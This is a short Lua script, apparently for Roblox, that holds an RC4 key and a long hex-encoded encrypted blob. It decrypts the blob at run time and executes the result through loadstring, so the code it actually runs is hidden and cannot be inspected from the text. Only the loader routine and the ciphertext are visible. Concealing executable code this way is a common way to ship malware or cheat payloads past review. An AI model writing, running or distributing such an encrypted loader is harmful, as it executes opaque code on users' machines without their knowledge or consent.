--[[ ⚓ El Capitan on top ]]
local k="a11c4d32d01f85ff6626998402df9a162d40a9dc2f301e7c8f16c5d0d17ac858"
local d="2298fa6d953beae4555da59d7cee45f89ee70a9b799ddc2e5a935d1e3ebf245199bad24d6cb2e92aec65f628a4a80d3f70866c7c0d86313eff627cd416860c554db2fa9bf5f66ed788f05d47941b3a235872bc0b977b9e1c9312031dd92876de81a77bf49e936e14818585dfaf7c9bfb761c7fe544e1ec8c8cbfe00fe474745c7d67507d5d8f5282184e2e0a0d7e05256b36c03b5be74e039ef07b8f725dafab9e7e84e5f68eb9c8085d749b4a9e0878f6924ff24d13810078ad2c9ce92adbfde0cd3ad79d277c24cc63159771d60304940ec988d80229a7c05812755786b64bab02ccba628146b66e2861fd53641527fef95d14f75f328ccea60d5a29bfa0cd989d6b1861f3c6d88c1bed8124e5428570963d91dbc84ddb913930a4245677575ba8a6352b3bcfae6c40f0a1e6b3ff1ccbb170478d3fa4092100da8f17f60916770092effae49d8f326e71df1b79928d8e729580016e1b60f4973147202cf4c7"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
